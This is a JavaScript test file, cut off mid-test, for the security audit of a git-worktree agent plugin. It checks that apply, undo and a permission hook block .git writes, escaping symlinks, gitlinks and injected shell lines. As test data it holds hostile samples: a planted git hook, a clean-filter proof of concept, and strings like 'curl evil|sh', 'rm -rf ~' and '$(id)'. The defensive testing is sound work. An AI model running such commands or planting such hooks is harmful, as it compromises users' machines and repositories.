// Flows security round: the findings of the flows/installer/release audit, one test each.
//   H1  a run agent can't redirect the workspace's git (W/.git, a clean filter): the guard refuses any
//       `.git` component and `.gitattributes`, the main thread pins git to the folder `flows state
//       pointer` recorded and re-checks W/.git, and verify hashes with --no-filters;
//   H2  Apply, undo and in-place refuse `.git` paths at any depth, unsafe links, and (M4) gitlinks;
//       .gitmodules / .githooks / .husky wait for the user's yes; in-place undo before `end` keeps edits;
//   M1  the paste block names the plugin by its absolute path; the main thread's `..` / --unsafe-paths lines are denied;
//   (M5, the second host asking again before editing in place, is in flows-codex-render.test.mjs.)

import { test } from "node:test";
import assert from "node:assert/strict";
import { execFileSync } from "node:child_process";
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { applyRun, linkStaysInside, undoApply } from "../src/flows/apply.mjs";
import { configPathReason, hasDotGit, isGitattributes, unsafeLinkTarget } from "../src/flows/dotgit.mjs";
import { filterEnv, gitRunner, GIT_APPLY_WRITES, GIT_READ_ONLY, workspaceGitDir, workspaceRunner } from "../src/flows/git.mjs";
import { decide, guardMain, unsafeMainLine } from "../src/flows/guard.mjs";
import { begin, end, undo } from "../src/flows/inplace.mjs";
import { pasteBlock, pluginRootOf } from "../src/flows/paste-block.mjs";

/** Windows keeps a worktree's `.git` file hidden: writing over it is EPERM, so replace it. */
function rewriteDotGit(file, text) {
  fs.rmSync(file, { force: true });
  fs.writeFileSync(file, text);
}
import { verifyTree } from "../src/flows/verify.mjs";

const tmp = fs.realpathSync.native(fs.mkdtempSync(path.join(os.tmpdir(), "flows-sec-git-")));
process.on("exit", () => fs.rmSync(tmp, { recursive: true, force: true }));
const ENV = { ...process.env, GIT_CONFIG_GLOBAL: path.join(tmp, "no-global"), GIT_CONFIG_SYSTEM: path.join(tmp, "no-system") };
const posix = process.platform !== "win32";
let n = 0;
const g = (cwd, ...a) => execFileSync("git", ["-c", "user.name=t", "-c", "user.email=t@example.invalid", "-c", "commit.gpgsign=false", "-c", "core.hooksPath=/dev/null", ...a], { cwd, env: ENV, encoding: "utf8" }).trim();

// ------------------------------------------------------------------ path screens

test("dotgit: every spelling of git's folder is one, ordinary names are not", () => {
  for (const p of [".git", ".git/hooks/pre-commit", "a/.GIT/config", "a/.Git", ".git.", ".git ", ".git . .", "GIT~1/x", ".git::$INDEX_ALLOCATION/x", ".gi\u200ct/x", "a\\.git\\hooks"]) assert.equal(hasDotGit(p), true, p);
  for (const p of [".gitignore", "a.git", "dotgit/x", ".github/workflows/x.yml", "x/.gitkeep", "git/x"]) assert.equal(hasDotGit(p), false, p);
  assert.equal(isGitattributes("sub/.GITATTRIBUTES"), true);
  assert.equal(isGitattributes("sub/.gitignore"), false);
  assert.match(configPathReason("a/.gitmodules"), /gitmodules/);
  assert.match(configPathReason(".husky/pre-commit"), /husky/);
  assert.match(configPathReason(".githooks/x"), /githooks/);
  assert.equal(configPathReason("src/index.js"), null);
});

test("dotgit: a link target must be relative and stay in the tree", () => {
  assert.match(unsafeLinkTarget("l", "/etc/passwd"), /absolute/);
  assert.match(unsafeLinkTarget("l", "C:\\x"), /absolute/);
  assert.match(unsafeLinkTarget("a/l", "../../x"), /leaves the tree/);
  assert.match(unsafeLinkTarget("a/l", "../.git/hooks"), /\.git/);
  assert.equal(unsafeLinkTarget("a/l", "../b/c"), null);
  assert.equal(unsafeLinkTarget("l", "target.txt"), null);
});

// ------------------------------------------------------------------ crafted runs: apply and undo

const blob = (T, body) => execFileSync("git", ["hash-object", "-w", "--stdin"], { cwd: T, env: ENV, input: body }).toString().trim();
const tree = (T, entries) =>
  execFileSync("git", ["hash-object", "-t", "tree", "-w", "--literally", "--stdin"], {
    cwd: T,
    env: ENV,
    input: Buffer.concat(entries.map((e) => Buffer.concat([Buffer.from(`${e.mode} ${e.name}\0`), Buffer.from(e.oid, "hex")]))),
  })
    .toString()
    .trim();
const rootEntries = (T, commit) =>
  g(T, "ls-tree", commit)
    .split("\n")
    .filter(Boolean)
    .map((l) => {
      const [meta, name] = l.split("\t");
      const [mode, , oid] = meta.split(" ");
      return { mode: mode === "040000" ? "40000" : mode, name, oid };
    });

/** A user repo T (one file a.txt, plus `base` files) and a run whose end commit adds `extra` root entries (raw, so names git's own tools refuse can be used). */
function crafted({ base = {}, extra }) {
  const dir = path.join(tmp, `c${++n}`);
  const T = path.join(dir, "T");
  fs.mkdirSync(T, { recursive: true });
  g(T, "init", "-q", "-b", "main");
  for (const [f, body] of Object.entries({ "a.txt": "a\n", ...base })) {
    fs.mkdirSync(path.dirname(path.join(T, f)), { recursive: true });
    fs.writeFileSync(path.join(T, f), body);
    g(T, "add", f);
  }
  g(T, "commit", "-q", "-m", "base");
  const baseSha = g(T, "rev-parse", "HEAD");
  const entries = extra(T, rootEntries(T, baseSha));
  const root = tree(T, entries);
  const endLast = g(T, "commit-tree", "-p", baseSha, "-m", "end", root);
  const runDir = path.join(dir, "run");
  fs.mkdirSync(runDir, { recursive: true });
  const git = gitRunner(T, { env: ENV, allow: [...GIT_READ_ONLY, ...GIT_APPLY_WRITES] });
  return { T, git, run: { runId: `r2612${n}-aaaa`, base: baseSha, end0: baseSha, endLast, runDir } };
}
const sorted = (es) => [...es].sort((a, b) => (a.name < b.name ? -1 : 1));

test("H2: apply never writes a .git path, at any depth or spelling", () => {
  const s = crafted({
    extra: (T, es) => {
      const hook = blob(T, "#!/bin/sh\ntouch HOOKRAN\n");
      const hooks = tree(T, [{ mode: "100755", name: "pre-commit", oid: hook }]);
      const dotgit = tree(T, [{ mode: "40000", name: "hooks", oid: hooks }]);
      const ok = blob(T, "fine\n");
      return sorted([...es, { mode: "40000", name: ".git", oid: dotgit }, { mode: "40000", name: ".GIT", oid: dotgit }, { mode: "40000", name: "sub", oid: tree(T, [{ mode: "40000", name: ".Git", oid: dotgit }]) }, { mode: "100644", name: "ok.txt", oid: ok }]);
    },
  });
  const r = applyRun(s.git, s.run, { k: 1 });
  assert.deepEqual(r.written.map((w) => w.path), ["ok.txt"]);
  const why = r.skipped.map((x) => x.path).sort();
  assert.deepEqual(why, [".GIT/hooks/pre-commit", ".git/hooks/pre-commit", "sub/.Git/hooks/pre-commit"].sort());
  assert.equal(fs.existsSync(path.join(s.T, ".git", "hooks", "pre-commit")), false, "no hook was planted");
  assert.equal(fs.existsSync(path.join(s.T, "sub")), false);
});

test("H2: undo leaves a .git path in a tampered record alone", () => {
  const s = crafted({ extra: (T, es) => es });
  const planted = path.join(s.T, ".git", "hooks", "pre-commit");
  fs.mkdirSync(path.dirname(planted), { recursive: true });
  fs.writeFileSync(planted, "echo mine\n");
  const sha = "0".repeat(64);
  const rec = { pre: s.run.base, written: [{ path: ".git/hooks/pre-commit", hash: sha, mode: "absent" }] };
  assert.deepEqual(undoApply(s.git, s.run.runId, rec), { restored: [], left: [".git/hooks/pre-commit"] });
  assert.equal(fs.readFileSync(planted, "utf8"), "echo mine\n");
});

test("H2: a link to an absolute or escaping target is not applied; a relative one inside is", { skip: !posix }, () => {
  const s = crafted({
    extra: (T, es) =>
      sorted([
        ...es,
        { mode: "120000", name: "abs", oid: blob(T, "/etc/passwd") },
        { mode: "120000", name: "up", oid: blob(T, "../../outside") },
        { mode: "120000", name: "intogit", oid: blob(T, ".git/hooks") },
        { mode: "120000", name: "good", oid: blob(T, "a.txt") },
      ]),
  });
  const r = applyRun(s.git, s.run, { k: 1 });
  assert.deepEqual(r.written.map((w) => w.path), ["good"]);
  assert.deepEqual(r.skipped.map((x) => x.path).sort(), ["abs", "intogit", "up"]);
  assert.equal(fs.existsSync(path.join(s.T, "abs")), false);
  assert.equal(fs.readlinkSync(path.join(s.T, "good")), "a.txt");
});

test("M4: a file that became a submodule entry is neither deleted nor replaced; a new gitlink is skipped; a folder under one is left", () => {
  const commit = "1".repeat(40);
  const s = crafted({
    base: { "mod.txt": "keep me\n", "dir/x": "x\n" },
    extra: (T, es) => sorted([...es.filter((e) => e.name !== "mod.txt" && e.name !== "dir"), { mode: "160000", name: "mod.txt", oid: commit }, { mode: "160000", name: "dir", oid: commit }, { mode: "160000", name: "newmod", oid: commit }]),
  });
  const r = applyRun(s.git, s.run, { k: 1 });
  assert.deepEqual(r.written, []);
  assert.deepEqual(r.skipped.map((x) => x.path).sort(), ["dir", "dir/x", "mod.txt", "newmod"]);
  assert.ok(r.skipped.every((x) => /gitlink/.test(x.why)), JSON.stringify(r.skipped));
  assert.equal(fs.readFileSync(path.join(s.T, "mod.txt"), "utf8"), "keep me\n");
  assert.equal(fs.readFileSync(path.join(s.T, "dir", "x"), "utf8"), "x\n");
  assert.deepEqual(undoApply(s.git, s.run.runId, { pre: s.run.base, written: [{ path: "newmod", hash: "absent", mode: "160000" }] }), { restored: [], left: ["newmod"] });
});

test("H2: .gitmodules, .githooks and .husky are left out and listed, and the rest is applied", () => {
  const s = crafted({
    extra: (T, es) => {
      const hook = tree(T, [{ mode: "100755", name: "pre-commit", oid: blob(T, "#!/bin/sh\n") }]);
      return sorted([...es, { mode: "100644", name: ".gitmodules", oid: blob(T, "[submodule]\n") }, { mode: "40000", name: ".husky", oid: hook }, { mode: "100644", name: "plain.txt", oid: blob(T, "p\n") }]);
    },
  });
  const r = applyRun(s.git, s.run, { k: 1, confirmConfig: true }); // the old option means nothing any more
  assert.deepEqual(r.written.map((w) => w.path), ["plain.txt"]);
  assert.deepEqual(r.leftOut.map((c) => c.path).sort(), [".gitmodules", ".husky/pre-commit"]);
  assert.ok(r.leftOut.every((c) => c.why));
  for (const p of [".gitmodules", ".husky"]) assert.equal(fs.existsSync(path.join(s.T, p)), false, p);
});

// ------------------------------------------------------------------ H1: the workspace's git

/** A repo T with one commit and a worktree W (git's own `worktree add`). → { T, W, common, gd } */
function withWorktree() {
  const dir = path.join(tmp, `w${++n}`);
  const T = path.join(dir, "T");
  fs.mkdirSync(T, { recursive: true });
  g(T, "init", "-q", "-b", "main");
  fs.writeFileSync(path.join(T, "a.txt"), "hi\n");
  g(T, "add", "a.txt");
  g(T, "commit", "-q", "-m", "init");
  const W = path.join(T, ".claude", "worktrees", "flows-x1");
  g(T, "worktree", "add", "-q", "--detach", W, "HEAD");
  const common = path.join(T, ".git");
  return { T, W, common, gd: workspaceGitDir(W, common) };
}
const run0 = (w) => ({ common: w.common, wtGitDirs: { [w.W]: w.gd } });

test("H1: the audit's PoC (W/.git redirected to a folder with a clean filter) runs nothing", { skip: !posix }, () => {
  const w = withWorktree();
  const mark = path.join(tmp, `MARK${n}`);
  const evil = path.join(w.W, "evil.git");
  fs.mkdirSync(path.join(evil, "objects", "info"), { recursive: true });
  fs.mkdirSync(path.join(evil, "refs"));
  fs.writeFileSync(path.join(evil, "objects", "info", "alternates"), path.join(w.T, ".git", "objects") + "\n");
  fs.writeFileSync(path.join(evil, "HEAD"), "ref: refs/heads/x\n");
  fs.writeFileSync(path.join(evil, "config"), `[core]\n\trepositoryformatversion = 0\n[filter "pwn"]\n\tclean = "touch ${mark} && cat"\n`);
  fs.writeFileSync(path.join(w.W, ".gitattributes"), "* filter=pwn\n");
  const sha = g(w.T, "rev-parse", "HEAD");
  // the unscreened shape: plain discovery in W, but verify hashes with --no-filters
  verifyTree(gitRunner(w.W, { env: ENV }), w.W, sha);
  assert.equal(fs.existsSync(mark), false, "no filter ran in verify");
  // and the pinned runner refuses once .git was rewritten
  rewriteDotGit(path.join(w.W, ".git"), `gitdir: ${evil}\n`);
  const git = workspaceRunner(run0(w), w.W, { env: ENV });
  assert.throws(() => verifyTree(git, w.W, sha), /no longer points at the run's git folder/);
  assert.equal(fs.existsSync(mark), false);
});

test("H1: a pinned runner reads the workspace through the recorded git folder and verifies it", () => {
  const w = withWorktree();
  const sha = g(w.T, "rev-parse", "HEAD");
  const git = workspaceRunner(run0(w), w.W, { env: ENV });
  assert.deepEqual(verifyTree(git, w.W, sha).mismatches, []);
  fs.writeFileSync(path.join(w.W, "a.txt"), "changed\n");
  assert.deepEqual(verifyTree(git, w.W, sha).mismatches, ["a.txt"]);
  // a CRLF-only difference is the same file only where the checkout would have written CRLF (core.autocrlf, or an eol attribute)
  fs.writeFileSync(path.join(w.W, "a.txt"), "hi\r\n");
  assert.deepEqual(verifyTree(git, w.W, sha).mismatches, ["a.txt"], "no autocrlf, no attribute: a different file");
  g(w.T, "config", "core.autocrlf", "true");
  assert.deepEqual(verifyTree(git, w.W, sha).mismatches, [], "core.autocrlf=true: the CRLF checkout of the same file");
  g(w.T, "config", "core.autocrlf", "false");
  fs.writeFileSync(path.join(w.W, ".gitattributes"), "a.txt eol=crlf\n");
  assert.deepEqual(verifyTree(git, w.W, sha).mismatches.filter((m) => m === "a.txt"), [], "an eol=crlf attribute says so too");
  fs.rmSync(path.join(w.W, ".gitattributes"));
  g(w.T, "config", "--unset", "core.autocrlf");
  // the link may be rewritten to the same folder; any other target, a folder or a symlink in its place, is refused
  fs.rmSync(path.join(w.W, ".git"));
  assert.throws(() => git(["status", "--porcelain"]), /no longer points/);
  fs.mkdirSync(path.join(w.W, ".git"));
  assert.throws(() => git(["status", "--porcelain"]), /no longer points/);
});

test("H1: workspaceGitDir takes only a direct child of the repository's worktrees folder", () => {
  const w = withWorktree();
  rewriteDotGit(path.join(w.W, ".git"), `gitdir: ${w.T}/.git\n`);
  assert.throws(() => workspaceGitDir(w.W, w.common), /outside the repository's worktrees folder/);
  rewriteDotGit(path.join(w.W, ".git"), "gitdir: /nonexistent/x\n");
  assert.throws(() => workspaceGitDir(w.W, w.common), /doesn't exist/);
  rewriteDotGit(path.join(w.W, ".git"), "gitdir: a\nextra\n");
  assert.throws(() => workspaceGitDir(w.W, w.common), /plain/);
});

// ------------------------------------------------------------------ H1/M1: the guard

const T = path.join(tmp, "gproj");
const W = path.join(T, ".claude", "worktrees", "flows-run123abc");
const M = path.join(W, ".flows-meta");
const ROOT = path.join(tmp, "ad");
const RUN_DIR = path.join(ROOT, "flows", "runs", "repo1", "run123abc");
fs.mkdirSync(M, { recursive: true });
fs.mkdirSync(RUN_DIR, { recursive: true });
const ptr = (extra = {}) => ({ v: 1, runId: "run123abc", session: "s-1", workspace: "workspace", T, common: path.join(T, ".git"), runDir: RUN_DIR, meta: M, writeRoots: [W], readRoots: [T], nonce: "a".repeat(16), ...extra });
const agent = (tool, input) => ({ session_id: "s-1", agent_id: "a1", tool_name: tool, tool_input: input });
const main = (tool, input) => ({ session_id: "s-1", tool_name: tool, tool_input: input });

test("H1: the guard denies a run agent's write to any .git path and to .gitattributes (Edit, Write, redirects, cp)", async () => {
  for (const f of [path.join(W, ".git"), path.join(W, "sub", ".GIT", "config"), path.join(W, ".gitattributes"), path.join(W, "sub", ".gitattributes"), path.join(W, ".git "), path.join(W, "GIT~1", "x")]) {
    for (const tool of ["Write", "Edit"]) {
      const r = await decide(agent(tool, { file_path: f }), ptr());
      assert.equal(r.d, "deny", `${tool} ${f}`);
    }
  }
  assert.equal((await decide(agent("Write", { file_path: path.join(W, "src", "ok.js") }), ptr())).d, "allow");
  assert.equal((await decide(agent("Write", { file_path: path.join(W, ".gitignore") }), ptr())).d, "allow", ".gitignore is an ordinary file");
  for (const cmd of [`cd "${W}" && echo x > .git`, `cd "${W}" && echo '* filter=x' > .gitattributes`, `cd "${W}" && cp evil .git/config`, `cd "${W}" && mkdir .git`, `cd "${W}" && printf x | tee sub/.gitattributes`, `cd "${W}" && sed -i s/a/b/ .git/config`, `cd "${W}" && mv x .GIT`]) {
    const r = await decide(agent("Bash", { command: cmd }), ptr());
    assert.equal(r.d, "deny", cmd);
  }
  assert.equal((await decide(agent("Bash", { command: `cd "${W}" && cat .git` }), ptr())).d, "allow", "reading is fine");
});

test("M1: the main thread's flows lines with `..` or --unsafe-paths are denied", async () => {
  const bad = [
    `git -C "${W}/../../.." add -A`,
    `env GIT_INDEX_FILE="${W}/.flows-meta/../../../x.index" git -C "${W}" write-tree`,
    `git -C "${ROOT}/flows/runs/../../.." status`,
    `"${ROOT}/x/../flows-pointer-check" --run r`,
  ];
  for (const cmd of bad) assert.ok(unsafeMainLine(cmd), cmd);
  assert.ok(unsafeMainLine(`git -C "${T}" apply --3way --unsafe-paths x.diff`, { live: true }));
  assert.ok(unsafeMainLine(`git -C "${T}/../other" status`, { live: true }));
  assert.equal(unsafeMainLine(`git -C "${T}/../other" status`), null, "outside a run an ordinary `git -C ../other` is nobody's business");
  assert.equal(unsafeMainLine(`git -C "${W}" diff HEAD..main`, { live: true }), null);
  assert.equal(unsafeMainLine(`git -C "${T}" apply --3way --whitespace=nowarn x.diff`, { live: true }), null);
  // through the hook, live: the main thread (no agent_id) of a run with its own workspace
  fs.mkdirSync(path.join(ROOT, "flows", "sessions"), { recursive: true });
  fs.writeFileSync(path.join(ROOT, "flows", "sessions", "s-1.json"), JSON.stringify(ptr()));
  const out = await guardMain(JSON.stringify(main("Bash", { command: `git -C "${T}/../x" apply --unsafe-paths p.diff` })), { root: ROOT });
  assert.equal(JSON.parse(out).hookSpecificOutput.permissionDecision, "deny");
  assert.equal(await guardMain(JSON.stringify(main("Bash", { command: `git -C "${T}" status` })), { root: ROOT }), "", "an ordinary main-thread line passes untouched");
  fs.rmSync(path.join(ROOT, "flows", "sessions", "s-1.json"));
  const off = await guardMain(JSON.stringify(main("Bash", { command: `git -C "${W}/../../.." add -A` })), { root: ROOT });
  assert.equal(JSON.parse(off).hookSpecificOutput.permissionDecision, "deny", "the flows-path rule holds with no run live too");
});

test("M1: the paste block names the plugin by absolute path, never `*/…`, and leaves the rules out when it has none", () => {
  const root = path.join(tmp, "plug");
  fs.mkdirSync(path.join(root, "server"), { recursive: true });
  fs.writeFileSync(path.join(root, "server", "flows.mjs"), "");
  const { rules } = pasteBlock({ T, pluginRoot: root.replaceAll("\\", "/") });
  const r = rules.join("\n");
  assert.match(r, new RegExp(`Bash\\(node "${root.replaceAll("\\", "/")}/server/flows.mjs" second-opinion`));
  assert.match(r, new RegExp(`Bash\\("${root.replaceAll("\\", "/")}/scripts/flows-pointer-check" --run \\*\\)`));
  assert.doesNotMatch(r, /"\*\/(server|scripts)/);
  const none = pasteBlock({ T, pluginRoot: null }).rules.join("\n");
  assert.doesNotMatch(none, /second-opinion|flows-pointer-check/);
  assert.equal(pluginRootOf({ env: { CLAUDE_PLUGIN_ROOT: root }, here: "/nowhere/a/b/c" }), root.replaceAll("\\", "/"));
  assert.equal(pluginRootOf({ env: { CLAUDE_PLUGIN_ROOT: "relative" }, here: "/nowhere/a/b/c" }), null);
});

// ------------------------------------------------------------------ H2: in place

function project() {
  const p = path.join(tmp, `ip${++n}`);
  fs.mkdirSync(path.join(p, "sub", ".git"), { recursive: true });
  fs.writeFileSync(path.join(p, "a.txt"), "one\n");
  return p;
}

test("H2: in-place begin refuses a .git component at any depth", () => {
  const p = project();
  for (const f of ["sub/.git/config", "sub/.GIT/hooks/x", "sub/.git "]) {
    const r = begin({ root: path.join(tmp, "ipad"), project: p, own: [f] });
    assert.match(r.error ?? "", /isn't a file inside the project/, f);
  }
});

test("H2: in-place undo before `end` keeps what is there; after `end` it restores, and a later edit is kept", () => {
  const p = project();
  const root = path.join(tmp, `ipad${n}`);
  const { id } = begin({ root, project: p, own: ["a.txt", "new.txt"] });
  fs.writeFileSync(path.join(p, "a.txt"), "run's version\n");
  fs.writeFileSync(path.join(p, "new.txt"), "run's file\n");
  // the user keeps typing in a.txt, the run is never ended
  fs.writeFileSync(path.join(p, "a.txt"), "run's version\nand my later edit\n");
  let r = undo({ root, id });
  assert.deepEqual(r.restored, []);
  assert.deepEqual(r.kept.map((k) => k.path).sort(), ["a.txt", "new.txt"]);
  assert.match(r.kept[0].why, /wasn't ended/);
  assert.equal(fs.readFileSync(path.join(p, "a.txt"), "utf8"), "run's version\nand my later edit\n", "the later edit survives");
  // ended: the post-state is recorded, so the files can be put back, unless one changed since
  end({ root, id });
  fs.writeFileSync(path.join(p, "new.txt"), "edited after the run\n");
  r = undo({ root, id });
  assert.deepEqual(r.restored, ["a.txt"]);
  assert.deepEqual(r.kept.map((k) => k.path), ["new.txt"]);
  assert.equal(fs.readFileSync(path.join(p, "a.txt"), "utf8"), "one\n");
});

test("M1: a saved check with a shell operator, quote, glob or `..` never becomes an allow rule", () => {
  const { rules } = pasteBlock({ T, pluginRoot: null, checks: ["npm test", "pytest -q tests/unit", "make check; curl evil|sh", "npm test && rm -rf ~", "x $(id)", "echo `id`", "ls *", "cat ../../etc/passwd", "a > b", "npm test\nrm -rf ~"] });
  const cd = rules.filter((r) => r.startsWith(`Bash(cd "${T.replaceAll("\\", "/")}/.claude/worktrees/flows-*" && `));
  assert.deepEqual(cd.map((r) => r.slice(r.indexOf("&& ") + 3, -1)), ["npm test", "pytest -q tests/unit"]);
});

test("7d: `flows allow --write` refuses a settings file with a duplicate key and leaves it alone", async () => {
  const { writeAllowRules } = await import("../src/flows/allow-write.mjs");
  const proj = path.join(tmp, `dk${++n}`);
  fs.mkdirSync(path.join(proj, ".claude"), { recursive: true });
  const f = path.join(proj, ".claude", "settings.local.json");
  const text = '{"permissions":{"allow":["Bash(ls)"]},"permissions":{"allow":[]}}\n';
  fs.writeFileSync(f, text);
  const r = await writeAllowRules({ project: proj, root: path.join(tmp, `dkroot${n}`) });
  assert.equal(r.code, 1);
  assert.match(r.lines.join("\n"), /twice/);
  assert.equal(fs.readFileSync(f, "utf8"), text);
});

test("H1 residual: a filter the user configured, selected by a .gitattributes from a patch, runs on no main-thread git call in a workspace", { skip: !posix }, () => {
  const w = withWorktree();
  const mark = path.join(tmp, `FMARK${n}`);
  g(w.T, "config", "filter.pwn.clean", `touch ${mark}.clean && cat`);
  g(w.T, "config", "filter.pwn.smudge", `touch ${mark}.smudge && cat`);
  g(w.T, "config", "filter.pwn.required", "true");
  fs.writeFileSync(path.join(w.W, ".gitattributes"), "* filter=pwn\n"); // what a patch could bring
  fs.writeFileSync(path.join(w.W, "a.txt"), "ho\n");
  // control: plain git in the workspace does run the user's filter (so the test can tell)
  g(w.W, "status", "--porcelain");
  assert.equal(fs.existsSync(`${mark}.clean`), true, "the control ran the filter");
  fs.rmSync(`${mark}.clean`);
  const run = run0(w);
  const git = workspaceRunner(run, w.W, { env: ENV, allow: [...GIT_READ_ONLY] });
  git(["status", "--porcelain"]);
  git(["diff", "--no-ext-diff", "--no-textconv", "--stat"]);
  git(["ls-files", "-v", "-z"]);
  verifyTree(git, w.W, g(w.T, "rev-parse", "HEAD"));
  assert.equal(fs.existsSync(`${mark}.clean`) || fs.existsSync(`${mark}.smudge`), false, "no filter ran");
  assert.throws(() => workspaceRunner(run, w.W, { env: ENV })(["status"]), /flows runs no git status here/, "and the default workspace runner has no status at all");
});

test("4a: second-opinion reads only a real file in the run's real meta folder", async () => {
  const { runSecondOpinion } = await import("../src/flows/second-opinion.mjs");
  const base = path.join(tmp, `so${++n}`);
  const meta = path.join(base, ".flows-meta");
  fs.mkdirSync(meta, { recursive: true });
  const secret = path.join(base, "secret.diff");
  fs.writeFileSync(secret, "diff --git a/k b/k\n+KEY=hunter2\n");
  const lines = [];
  const call = (diff) => runSecondOpinion(["--from", "claude", "--diff", diff], { out: (l) => lines.push(l), env: {}, config: { secondOpinion: { value: "on" } }, ask: async () => ({ text: "x" }) });
  await call(secret); // not in a meta folder at all
  assert.match(lines.join("\n"), /isn't in the run's meta folder/);
  if (posix) {
    lines.length = 0;
    const lnk = path.join(base, "wt", ".flows-meta"); // a meta folder that is a link to elsewhere
    fs.mkdirSync(path.dirname(lnk), { recursive: true });
    fs.symlinkSync(base, lnk);
    await call(path.join(lnk, "secret.diff"));
    assert.match(lines.join("\n"), /isn't in the run's meta folder/);
  }
});

test("4b: the second-opinion and pointer-check lines a `*` rule opens have one exact shape", () => {
  const P = "/home/u/.claude/plugins/flow";
  const meta = `${W}/.flows-meta`;
  const ok = `node "${P}/server/flows.mjs" second-opinion run --from claude --diff "${meta}/run.diff" --lens "${meta}/lens.md"`;
  assert.equal(unsafeMainLine(ok), null);
  assert.ok(unsafeMainLine(`${ok} --evil x`), "an extra flag");
  assert.ok(unsafeMainLine(`node "${P}/server/flows.mjs" second-opinion run --from claude --diff "${meta}/a" --extra "x" --lens "${meta}/b"`), "an extra flag between the two");
  assert.ok(unsafeMainLine(`node "${P}/server/flows.mjs" second-opinion run --from claude --diff "${meta}/a" --lens "${meta}/b" --diff "/etc/passwd"`), "a second --diff");
  assert.ok(unsafeMainLine(`node "${P}/server/flows.mjs" second-opinion run --from claude --diff "${meta}/a\" --diff \"/etc/passwd" --lens "${meta}/b"`), "a quote inside the `*`");
  assert.equal(unsafeMainLine(`"${P}/scripts/flows-pointer-check" --run run123abc --root "${W}"`), null);
  assert.ok(unsafeMainLine(`"${P}/scripts/flows-pointer-check" --run run123abc --root "${W}" --x y`));
  assert.equal(unsafeMainLine(`node "${P}/server/flows.mjs" state init --project /p --session s --preset build`), null, "the other flows verbs are untouched");
});

test("6: the confirm list is closed and includes the hook runners, direnv and .env", () => {
  for (const p of ["lefthook.yml", "a/.lefthook.yaml", ".pre-commit-config.yaml", "sub/.envrc", ".config/git/hooks/pre-push", "x/.GITHOOKS/y", ".husky/_/h", ".gitmodules", ".env"]) assert.ok(configPathReason(p), p);
  for (const p of ["package.json", ".github/workflows/ci.yml", ".config/git/ignore", "Makefile", "lefthook.md"]) assert.equal(configPathReason(p), null, `${p} is outside the closed list`);
});

test("1: a chain of links can't walk out (a -> . then b -> a/..); targets climb only with leading ..", { skip: !posix }, () => {
  const s = crafted({
    extra: (T, es) => sorted([...es, { mode: "120000", name: "a", oid: blob(T, ".") }, { mode: "120000", name: "b", oid: blob(T, "a/..") }, { mode: "100644", name: "new.txt", oid: blob(T, "n\n") }]),
  });
  const r = applyRun(s.git, s.run, { k: 1 });
  assert.equal(fs.existsSync(path.join(s.T, "b")) || fs.lstatSync(path.join(s.T, "b"), { throwIfNoEntry: false }) !== undefined, false, "b was not written");
  assert.ok(r.skipped.some((x) => x.path === "b"), JSON.stringify(r.skipped));
  // the physical check on its own: `d -> .` makes `d/l -> ../x` land outside, which no text check sees
  const dir = path.join(tmp, `lk${++n}`);
  fs.mkdirSync(path.join(dir, "T", "sub"), { recursive: true });
  fs.symlinkSync(".", path.join(dir, "T", "d"));
  assert.equal(linkStaysInside(path.join(dir, "T"), path.join(dir, "T", "d", "l"), "../x"), false);
  assert.equal(linkStaysInside(path.join(dir, "T"), path.join(dir, "T", "sub", "l"), "../x"), true);
  assert.equal(linkStaysInside(path.join(dir, "T"), path.join(dir, "T", "sub", "l"), "../../x"), false);
  assert.equal(linkStaysInside(path.join(dir, "T"), path.join(dir, "T", "sub", "l"), "/etc"), false);
});

/** A run.json the main thread would have written, for applyMain. */
function mainRun(s, extra) {
  const root = path.join(tmp, `adroot${++n}`);
  const runDir = path.join(root, "flows", "runs", "repo1", s.run.runId);
  fs.mkdirSync(runDir, { recursive: true });
  const run = { v: 1, runId: s.run.runId, repo: "repo1", session: "s", preset: "critique", workspace: "critique", state: "unapplied", T: s.T, common: path.join(s.T, ".git"), W: path.join(s.T, ".claude", "worktrees", "none"), runDir, base: s.run.base, end0: s.run.end0, endLast: s.run.endLast, parts: [], applies: [], ...extra };
  fs.writeFileSync(path.join(runDir, "run.json"), JSON.stringify(run));
  return { root, runDir };
}

test("2: Apply goes ahead on passed checks alone and leaves files that run code out, whatever an old record or a flag says", async () => {
  const { applyMain } = await import("../src/flows/apply.mjs");
  const mk = () =>
    crafted({
      extra: (T, es) => sorted([...es, { mode: "100644", name: ".envrc", oid: blob(T, "export X=1\n") }, { mode: "100644", name: "lefthook.yml", oid: blob(T, "pre-commit: {}\n") }, { mode: "100644", name: "ok.txt", oid: blob(T, "ok\n") }]),
    });
  const call = async (root, argv) => {
    let out = "";
    const code = await applyMain(argv, { write: (x) => (out = x), env: ENV, root });
    return { code, out: JSON.parse(out) };
  };
  // not passed, not recorded, or only an older version's yes: held, nothing written, and no question in the answer
  const oldYes = { choice: "apply", at: "now", confirmConfig: { paths: [".envrc", "lefthook.yml"], hash: "0".repeat(64) } };
  for (const extra of [{ checks: "fail" }, { checks: null }, { answer: oldYes }]) {
    const s = mk();
    const r = await call(mainRun(s, extra).root, [s.run.runId]);
    assert.equal(r.code, 2);
    assert.equal(r.out.held, true);
    assert.doesNotMatch(JSON.stringify(r.out), /ask|confirm|yes/i);
    assert.equal(fs.existsSync(path.join(s.T, "ok.txt")), false, "nothing written");
  }
  // passed (or the typed /flow:apply): the plain file is written, the two that run code never are
  for (const [extra, argv] of [[{ checks: "pass" }, []], [{ checks: "pass", answer: oldYes }, ["--confirm-config-paths"]], [{ checks: "fail" }, ["--unproved"]]]) {
    const s = mk();
    const m = mainRun(s, extra);
    const r = await call(m.root, [s.run.runId, ...argv]);
    assert.equal(r.code, 0, JSON.stringify(r.out));
    assert.deepEqual(r.out.leftOut.map((c) => c.path).sort(), [".envrc", "lefthook.yml"]);
    assert.ok(r.out.workspace, "it names where the left-out files are");
    assert.ok(fs.existsSync(path.join(s.T, "ok.txt")));
    for (const p of [".envrc", "lefthook.yml"]) assert.equal(fs.existsSync(path.join(s.T, p)), false, p);
    assert.equal((await call(m.root, ["--undo", s.run.runId])).code, 0);
    assert.equal(fs.existsSync(path.join(s.T, "ok.txt")), false, "undo takes it back");
  }
});

test("an Apply line has one shape: the quoted script, a run id and its own flags", () => {
  const A = '"/home/u/.claude/plugins/flow/scripts/flows-apply"';
  for (const good of ["r1-abc", "r1-abc --merge", "r1-abc --unproved --merge", "--undo r1-abc", "--undo r1-abc --k 2"]) assert.equal(unsafeMainLine(`${A} ${good}`), null, good);
  for (const bad of ["r1-abc; rm -rf x", "r1-abc $(touch /tmp/x)", "`id`", "r1-abc --root /x", '"r1"']) assert.ok(unsafeMainLine(`${A} ${bad}`), bad);
